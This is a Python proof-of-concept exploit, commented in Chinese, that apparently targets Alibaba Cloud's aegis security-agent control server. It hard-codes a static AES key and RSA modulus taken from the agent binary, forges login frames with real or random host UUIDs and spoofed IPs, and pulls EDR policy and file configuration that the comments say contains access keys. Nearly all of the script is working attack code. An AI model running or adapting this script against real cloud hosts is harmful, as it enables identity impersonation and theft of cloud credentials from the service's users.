# 阿里云 aegis jsrv 控制面 无鉴权身份冒充 + 配置/凭据读取 PoC
#
# 实测环境：阿里云 ECS（VPC 内）→ 100.100.30.26:80
# 依赖：python3 + pycryptodome
# 用法：python3 aegis_jsrv_unauth_identity.py <host> <port> [all|deep|ident]
#
# 协议：帧 = struct('>HI', 0x000e, len(body)) + body
#       body(上行) = base64(明文JSON)
#       body(下行) = base64(AES-256-ECB/PKCS7)，key 硬编码于 libaegisNetWork.so .rodata

import base64, json, os, random, socket, struct, sys, time
from Crypto.Cipher import AES

STATIC_KEY = b"9EA30BBC-C049-45E4-8247-4440D958"
MOD_N = int("cfd5107ddfeee329d9b2c98242c6e9a1c00e7bd5afbce58a35f4b610a23263fd9bef7764093efb869587ce5eadcefb6eb664154d7ddd1f07f5a998e0b113a79845b141ee25634a999080e05a70f31378f89a8c4c0199006a43c9a032323fe4404e6ee73c400232149d0bb66b4a3f4d6b004b5ef60eae18c10e1561d126856a7b", 16)
REAL_UUID = "29b6ad45-bf8a-45af-aa41-b0137f39dcd5"   # 换成目标主机上 aegis agent 的真实 uuid 更有价值


def aes_dec(ct):
    pt = AES.new(STATIC_KEY, AES.MODE_ECB).decrypt(ct)
    p = pt[-1] if pt else 0
    if 1 <= p <= 16 and pt.endswith(bytes([p]) * p):
        pt = pt[:-p]
    return pt


def pkcs1(msg, n, e=65537):
    """RSA PKCS#1 v1.5 加密（仅用于构造 ck 字段，服务端不实质校验）"""
    k = (n.bit_length() + 7) // 8
    ps = bytes(random.randint(1, 255) for _ in range(k - 3 - len(msg)))
    return pow(int.from_bytes(b'\x00\x02' + ps + b'\x00' + msg, 'big'), e, n).to_bytes(k, 'big')


def enc_frame(obj):
    body = base64.b64encode(json.dumps(obj, separators=(',', ':')).encode())
    return struct.pack('>HI', 0x000e, len(body)) + body


def login_frame(ip, uuid, seq=1, ck=True):
    obj = {'app': 'AliYunDun', 'app_version': 'aegis_13_05', 'ip': ip, 'seq': seq,
           'uuid': uuid, 'version': '1.0', 'traceId': '', 'safe_mode': 0,
           'type': 'T_MSG_LOGIN'}
    if ck:
        key32 = struct.pack('<I', int(time.time()) & 0xffffffff) + os.urandom(28)
        obj['ck'] = base64.b64encode(pkcs1(key32, MOD_N)).decode()
        obj['key_mode'] = '1'
    return obj


def pull_conf_frame(ip, uuid, seq=2, ftype='T_MSG_PULL_CONF'):
    return {'app': 'AliYunDun', 'app_version': 'aegis_13_05', 'ip': ip, 'seq': seq,
            'uuid': uuid, 'version': '1.0', 'safe_mode': 0, 'type': ftype,
            'data': {'machine_type': 'ecs', 'cpu_count': '2', 'mem_total_mb': '3691'}}


class Conn:
    def __init__(self, host, port, tag):
        self.tag = tag
        self.buf = b''
        self.frames = []
        self.t0 = time.time()
        self.s = socket.socket()
        self.s.settimeout(0.5)
        self.s.connect((host, port))

    def _parse(self):
        while len(self.buf) >= 6:
            t, ln = struct.unpack('>HI', self.buf[:6])
            if len(self.buf) < 6 + ln:
                return
            body = self.buf[6:6 + ln]
            self.buf = self.buf[6 + ln:]
            rec = {'t': '%.2f' % (time.time() - self.t0), 'type': hex(t), 'blen': len(body)}
            try:
                rec['plain'] = aes_dec(base64.b64decode(body)).decode('utf-8', 'replace')
            except Exception as e:
                rec['err'] = str(e)
                rec['hex'] = body[:80].hex()
            self.frames.append(rec)
            print('[%s +%ss] FRAME type=%s blen=%d' % (self.tag, rec['t'], rec['type'], rec['blen']))
            print('    %s' % rec.get('plain', rec.get('err', '')))

    def send(self, obj):
        fr = enc_frame(obj)
        self.s.sendall(fr)
        print('[%s +%.2fs] >> SENT type=%s len=%d uuid=%s ip=%s'
              % (self.tag, time.time() - self.t0, obj.get('type'), len(fr),
                 obj.get('uuid'), obj.get('ip')))

    def drain(self, secs):
        end = time.time() + secs
        while time.time() < end:
            try:
                d = self.s.recv(65536)
                if not d:
                    print('[%s +%.2fs] EOF' % (self.tag, time.time() - self.t0))
                    break
                self.buf += d
                self._parse()
            except socket.timeout:
                pass
            except Exception as e:
                print('[%s] recv err %s' % (self.tag, e))
                break

    def close(self):
        try:
            self.s.close()
        except Exception:
            pass


def test(host, port, tag, ip, uuid, hold_after_login, do_pull=False, pull_hold=8,
         do_file_conf=False):
    print('\n========== %s : %s:%d uuid=%s ip=%s ==========' % (tag, host, port, uuid, ip))
    c = Conn(host, port, tag)
    c.send(login_frame(ip, uuid))
    c.drain(hold_after_login)
    if do_pull:
        c.send(pull_conf_frame(ip, uuid, seq=len(c.frames) + 1, ftype='T_MSG_PULL_CONF'))
        c.drain(pull_hold)
    if do_file_conf:
        c.send(pull_conf_frame(ip, uuid, seq=len(c.frames) + 1, ftype='T_MSG_PULL_FILE_CONF'))
        c.drain(pull_hold)
    c.close()
    print('---- %s SUMMARY frames=%d ----' % (tag, len(c.frames)))
    for f in c.frames:
        print('  ', f['t'], f['type'], (f.get('plain') or f.get('err')))
    return c.frames


if __name__ == '__main__':
    host = sys.argv[1] if len(sys.argv) > 1 else '100.100.30.26'
    port = int(sys.argv[2]) if len(sys.argv) > 2 else 80
    mode = sys.argv[3] if len(sys.argv) > 3 else 'all'
    if mode in ('all', 'deep'):
        # 真实身份：login + 完整 EDR 策略 + 文件配置凭据（sk/ak）
        test(host, port, 'DEEP-real-uuid', '172.24.54.65', REAL_UUID, 15,
             do_pull=True, pull_hold=10, do_file_conf=True)
    if mode in ('all', 'ident'):
        # 身份冒充/身份信任度对照
        test(host, port, 'ID-a-diffip', '172.24.54.66', REAL_UUID, 8)
        test(host, port, 'ID-b-dockerip', '10.255.0.1', REAL_UUID, 8)
        test(host, port, 'ID-c-randuuid', '172.24.54.65',
             '11111111-2222-3333-4444-555555555555', 8,
             do_pull=True, do_file_conf=True)
